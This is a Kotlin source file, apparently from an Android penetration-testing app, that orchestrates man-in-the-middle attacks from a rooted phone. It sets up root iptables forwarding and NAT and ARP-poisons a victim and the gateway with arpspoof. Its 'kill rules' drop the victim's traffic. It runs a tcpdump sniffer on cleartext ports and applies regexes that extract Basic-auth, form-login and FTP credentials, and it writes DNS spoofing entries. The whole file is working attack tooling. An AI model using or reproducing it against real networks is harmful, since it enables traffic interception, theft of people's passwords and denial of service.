package org.csploit.strix.data

import kotlinx.coroutines.NonCancellable
import kotlinx.coroutines.flow.Flow
import kotlinx.coroutines.sync.Mutex
import kotlinx.coroutines.sync.withLock
import kotlinx.coroutines.withContext
import org.csploit.strix.core.Logger
import org.csploit.strix.core.ProcessEvent
import org.csploit.strix.core.ProcessManager
import org.csploit.strix.core.ProcessTermination
import org.csploit.strix.core.shellQuote
import org.csploit.strix.data.MitmCommands.TETHER_FORWARD
import org.csploit.strix.data.MitmCommands.cleanupCommands
import org.csploit.strix.data.MitmCommands.killCommands
import org.csploit.strix.data.MitmCommands.restoreCommands
import org.csploit.strix.data.MitmCommands.setupCommands
import org.csploit.strix.data.NetSnapshotParsing.parseChainRules
import org.csploit.strix.data.NetSnapshotParsing.parsePolicy
import org.csploit.strix.data.NetSnapshotParsing.sysctlValue
import java.io.File
import java.util.concurrent.ConcurrentHashMap
import javax.inject.Inject
import javax.inject.Singleton

/**
 * Orchestrates MITM attacks on Android 13+.
 *
 * Android 13 forwarding requires (discovered empirically on Samsung A12):
 *   - ndc ipfwd enable (not sysctl — netd reverts sysctl)
 *   - iptables -F tetherctrl_FORWARD (removes DROP-all rule that blocks forwarding)
 *     NOTE: do NOT flush the entire filter table (-F) — breaks Android networking
 *     NOTE: do NOT flush raw table (-t raw -F) — removes BPF rules permanently
 *   - iptables -P FORWARD ACCEPT
 *   - iptables -t nat MASQUERADE
 *   - ip route default (Android without SIM may lack default route)
 *   - send_redirects=0 (kernel sends ICMP redirects instead of forwarding)
 *   - ip rule iif wlan0 pref 31500 (Android rule 32000:unreachable drops forwarded pkts)
 *
 * Each command must run as a separate su -c call (single shell scripts don't
 * apply iptables/ndc changes correctly on KernelSU).
 *
 * Setup is idempotent and cleanup restores the device to the state captured in
 * [snapshot] before the first setup ran, so repeated runs never pile up rules
 * nor leave FORWARD policy / send_redirects / ip_forward altered.
 */
@Singleton
class MitmRunner @Inject constructor(
    private val processManager: ProcessManager,
    private val toolManager: ToolManager,
    private val networkManager: NetworkManager,
) {

    private data class CommandResult(val code: Int, val stdout: List<String>)

    /** Serializes setup/cleanup so a teardown never interleaves with the next run's setup. */
    private val mutex = Mutex()

    @Volatile
    private var snapshot: NetSnapshot? = null

    /**
     * Identifies the session allowed to mutate and restore the shared network
     * configuration. A second session is rejected instead of restoring the
     * first session's rules while it is still running.
     */
    @Volatile
    private var activeOwner: String? = null

    /**
     * Kill rules are shared iptables state, just like the forwarding setup.
     * Track their owner so a rejected second session cannot remove the active
     * session's rules for an overlapping target.
     */
    private val killRuleOwners = ConcurrentHashMap<String, String>()

    fun exec(command: String): Flow<ProcessEvent> {
        return processManager.execute(command = command)
    }

    /**
     * Configure forwarding/NAT for MITM — each command as a separate su -c.
     * Idempotent: our rules are inserted only if absent, so repeated runs
     * never pile up copies. [cleanup] reverts whatever was applied, whether
     * setup finished or was cancelled part-way.
     */
    suspend fun setup(owner: String, mode: MitmMode, log: (String) -> Unit) = mutex.withLock {
        require(owner.isNotBlank()) { "MITM owner is required" }
        check(activeOwner == null || activeOwner == owner) {
            "Another MITM session is already active"
        }

        // Claim ownership before the first command so a partially failed setup
        // can still be restored by the same owner.
        activeOwner = owner
        val net = networkManager.detectNetwork()
            ?: error("No WiFi network detected")
        val iface = net.interfaceName
        val gateway = net.gatewayIp

        if (snapshot == null) {
            snapshot = captureSnapshot(iface, gateway)
        }
        for (cmd in setupCommands(iface, gateway, mode)) {
            log("[+] $cmd")
            val result = run(cmd)
            if (result.code != 0) {
                // Keep the published single-host behavior: some Android
                // variants return a non-zero status for a best-effort setup
                // command even though the requested state was applied.
                Logger.warning("MitmRunner: setup command returned ${result.code}: $cmd")
            }
        }
    }

    /**
     * Revert everything [setup] may have changed: our NAT/REDIRECT rules and
     * the policy-routing rule (every copy), the default route if we added it,
     * FORWARD policy, tetherctrl_FORWARD rules, send_redirects, ip_forward.
     * Non-cancellable. Only the owner that ran setup may restore the shared
     * network state, so a rejected second session cannot break the active one.
     */
    suspend fun cleanup(owner: String, mode: MitmMode) = withContext(NonCancellable) {
        mutex.withLock {
            if (activeOwner != owner) {
                Logger.warning("MitmRunner: ignoring cleanup from non-owner '$owner'")
                return@withLock
            }

            val snap = snapshot
            val iface = snap?.iface
                ?: networkManager.detectNetwork()?.interfaceName
                ?: "wlan0"
            // Remove only the KILL rules actually installed by this owner.
            // A rejected second session never reaches this branch.
            val ownedKillTargets = killRuleOwners.entries
                .filter { it.value == owner }
                .map { it.key }
            for (target in ownedKillTargets) {
                runCatching { removeKillRules(owner, target) }
                    .onFailure { Logger.error("MITM kill-rule cleanup failed: ${it.message}") }
            }

            for (cmd in cleanupCommands(iface, mode)) run(cmd)

            // Restore the surgically-flushed DROP-all rules, but only if netd
            // hasn't already repopulated the chain (e.g. tethering toggled).
            if (snap != null && snap.tetherForwardRules.isNotEmpty()) {
                val current = parseChainRules(run("iptables -S $TETHER_FORWARD").stdout)
                if (current.isEmpty()) {
                    for (rule in snap.tetherForwardRules) run("iptables $rule")
                }
            }

            for (cmd in restoreCommands(snap, iface)) run(cmd)
            snapshot = null
            activeOwner = null
        }
    }

    /**
     * Drop traffic forwarded to/from the victim, killing their connectivity
     * while we keep poisoning their ARP. Idempotent and owner-scoped.
     *
     * If cancellation lands between two iptables commands, the partial rules
     * are rolled back before this function returns.
     */
    suspend fun applyKillRules(owner: String, targetIp: String, log: (String) -> Unit) {
        check(activeOwner == owner) { "MITM kill rules require the active owner" }
        val victim = NetworkTarget.requireIpv4(targetIp)
        try {
            for (cmd in killCommands(victim, enable = true)) {
                log("[+] $cmd")
                runChecked(cmd)
            }
            killRuleOwners[victim] = owner
        } catch (failure: Throwable) {
            withContext(NonCancellable) {
                for (cmd in killCommands(victim, enable = false)) {
                    run(cmd)
                }
            }
            throw failure
        }
    }

    /**
     * Remove every copy of the kill rules for [targetIp], but only when they
     * were installed by [owner]. Never cancelled half-way.
     */
    suspend fun removeKillRules(owner: String, targetIp: String): Unit = withContext(NonCancellable) {
        val victim = NetworkTarget.requireIpv4(targetIp)
        val ruleOwner = killRuleOwners[victim]
        if (ruleOwner != owner) {
            Logger.warning(
                "MitmRunner: ignoring kill-rule removal from non-owner '$owner' for $victim",
            )
            return@withContext
        }

        var failure: String? = null
        for (cmd in killCommands(victim, enable = false)) {
            val result = run(cmd)
            if (result.code != 0 && failure == null) {
                failure = "$cmd (exit ${result.code})"
            }
        }
        if (failure == null) {
            killRuleOwners.remove(victim, owner)
        } else {
            throw IllegalStateException("Could not remove kill rules for $victim: $failure")
        }
    }

    /**
     * Start arpspoof for one direction (long-running, absolute path).
     *
     * [reverse] poisons the gateway's cache entry for [targetIp], completing
     * the two-sided ARP poison used by multi-target attacks.
     */
    fun startArpSpoof(targetIp: String, reverse: Boolean = false): Flow<ProcessEvent> {
        val net = networkManager.detectNetwork()
            ?: error("No WiFi network detected")
        val victim = NetworkTarget.requireIpv4(targetIp)
        val gateway = NetworkTarget.requireIpv4(net.gatewayIp)
        val poisonTarget = if (reverse) gateway else victim
        val poisonHost = if (reverse) victim else gateway

        return processManager.execute(
            command = buildString {
                append(toolManager.toolsPath).append("bin/arpspoof")
                append(" -i ").append(shellQuote(net.interfaceName))
                append(" -t ").append(shellQuote(poisonTarget))
                append(' ').append(shellQuote(poisonHost))
            },
            termination = ProcessTermination.INTERRUPT,
            waitForTermination = true,
        )
    }

    /**
     * Start tcpdump credential sniffer (absolute path). The stdout stream and
     * its BPF expression remain unchanged for the single-target flow.
     */
    fun startCredentialSniffer(targetIp: String): Flow<ProcessEvent> {
        val net = networkManager.detectNetwork()
            ?: error("No WiFi network detected")
        val victim = NetworkTarget.requireIpv4(targetIp)
        val filter = "host $victim and " +
            "(port 80 or port 21 or port 23 or port 25 or port 110 or port 143 or port 8080)"

        return processManager.execute(
            command = buildString {
                append(toolManager.toolsPath).append("bin/tcpdump")
                append(" -i ").append(shellQuote(net.interfaceName))
                append(" -A -l -s 0 ")
                append(shellQuote(filter))
            },
            termination = ProcessTermination.INTERRUPT,
            waitForTermination = true,
        )
    }

    /**
     * DNS spoofing on Android is handled by the native Kotlin DnsSpoofServer,
     * not by ettercap. See DnsSpoofServer.kt for rationale (ettercap's
     * dns_spoof plugin needs either -M arp:remote — whose ARP poisoner thread
     * deadlocks on bionic — or active mode to send replies, neither of which
     * works reliably out of the box on Android). The server is wired directly
     * from MitmViewModel; this class only ships the iptables rule that diverts
     * victim traffic to the server.
     */

    // --- snapshot helpers ---

    private suspend fun captureSnapshot(iface: String, gateway: String): NetSnapshot {
        fun firstLine(r: CommandResult) = r.stdout.firstOrNull()?.trim()
        return NetSnapshot(
            iface = iface,
            gateway = gateway,
            ipForward = sysctlValue(firstLine(run("cat /proc/sys/net/ipv4/ip_forward"))),
            sendRedirectsAll = sysctlValue(firstLine(run("cat /proc/sys/net/ipv4/conf/all/send_redirects"))),
            sendRedirectsIface = sysctlValue(firstLine(run("cat /proc/sys/net/ipv4/conf/$iface/send_redirects"))),
            forwardPolicy = parsePolicy(run("iptables -S FORWARD").stdout),
            tetherForwardRules = parseChainRules(run("iptables -S $TETHER_FORWARD").stdout),
            // No default route now means setup's `ip route add default` created one.
            addedDefaultRoute = run("ip route show default").stdout.none { it.isNotBlank() },
        )
    }

    /** Run one command as its own su -c call, collecting stdout and the exit code. */
    private suspend fun run(command: String): CommandResult {
        val out = mutableListOf<String>()
        var code = 0
        processManager.execute(command = command, waitForTermination = true).collect { event ->
            when (event) {
                is ProcessEvent.StdoutLine -> out.add(event.line)
                is ProcessEvent.StderrLine -> {}
                is ProcessEvent.Exited -> code = event.code
                is ProcessEvent.Killed -> code = 128 + event.signal
            }
        }
        return CommandResult(code, out)
    }

    /** Run a state-changing command and fail when the shell reports an error. */
    private suspend fun runChecked(command: String): CommandResult {
        val result = run(command)
        check(result.code == 0) { "$command failed with exit code ${result.code}" }
        return result
    }

    private fun writeDnsEntries(entries: List<DnsEntry>) {
        val etterDir = File(toolManager.toolsPath, "etc/ettercap")
        val dnsFile = File(etterDir, "etter.dns")
        val content = buildString {
            appendLine("# Generated by Strix — DNS spoof entries")
            for (entry in entries) {
                appendLine("${entry.hostname}\tA\t${entry.address}")
                appendLine("${entry.hostname}\tPTR\t${entry.address}")
            }
        }
        dnsFile.writeText(content)
        dnsFile.setReadable(true, false)
    }

    companion object {
        val BASIC_AUTH_REGEX = Regex(
            """Authorization:\s*Basic\s+(\S+)""", RegexOption.IGNORE_CASE
        )
        val POST_CRED_REGEX = Regex(
            """(?:user(?:name)?|login|email)=([^&\s]+).*?(?:pass(?:word)?|pwd)=([^&\s]+)""",
            RegexOption.IGNORE_CASE,
        )
        val FTP_REGEX = Regex(
            """^(USER|PASS)\s+(.+)""", RegexOption.IGNORE_CASE
        )
    }
}
